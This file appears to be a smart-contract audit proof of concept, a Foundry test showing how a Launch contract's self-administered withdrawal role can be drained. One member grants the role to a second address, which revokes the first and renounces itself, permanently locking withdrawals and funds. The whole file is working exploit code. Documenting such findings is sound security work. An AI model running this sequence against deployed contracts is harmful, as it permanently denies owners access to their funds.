// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";

contract Exploit_530_L11b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("dos_blocked", 1);
        _impact("fund_lock", 1);

        address A = testWithdrawalAddress; // initial WITHDRAWAL_ROLE member
        uint256 pkB = 0xB0B;
        address B = vm.addr(pkB);

        _attacker(B);
        _victim(A);
        _protocol(address(launch));

        bytes32 role = launch.WITHDRAWAL_ROLE();

        // A (trusted withdrawal role member) grants role to B
        vm.prank(A);
        launch.grantRole(role, B);
        assertEq(launch.getRoleMemberCount(role), 2, "two members");

        // Probe before: A can update withdrawal address
        bytes memory data1 = abi.encodeWithSelector(Launch.setWithdrawalAddress.selector, address(1));
        vm.prank(A);
        bool okBefore = _probe("withdrawalRoleAction", address(launch), data1);
        assertTrue(okBefore, "before should succeed");

        // Attack: B revokes A, then B renounces itself -> role fully drained
        vm.startPrank(B);
        launch.revokeRole(role, A);
        assertEq(launch.getRoleMemberCount(role), 1, "one member left");
        launch.renounceRole(role, B);
        vm.stopPrank();

        assertEq(launch.getRoleMemberCount(role), 0, "role drained");

        // Probe after: A can no longer update withdrawal address
        bytes memory data2 = abi.encodeWithSelector(
            Launch.setWithdrawalAddress.selector, address(type(uint160).max)
        );
        vm.prank(A);
        bool okAfter = _probe("withdrawalRoleAction", address(launch), data2);
        assertFalse(okAfter, "after should revert");

        // Role cannot be restored even by admin (WITHDRAWAL_ROLE is its own admin)
        vm.prank(admin.addr);
        (bool restored,) = address(launch).call(
            abi.encodeWithSelector(Launch.grantRole.selector, role, address(0x9999))
        );
        assertFalse(restored, "role cannot be restored");

        // getRoleMember reverts when empty
        (bool okMember,) = address(launch).staticcall(
            abi.encodeWithSignature("getRoleMember(bytes32,uint256)", role, uint256(0))
        );
        assertFalse(okMember, "no members");
    }
}
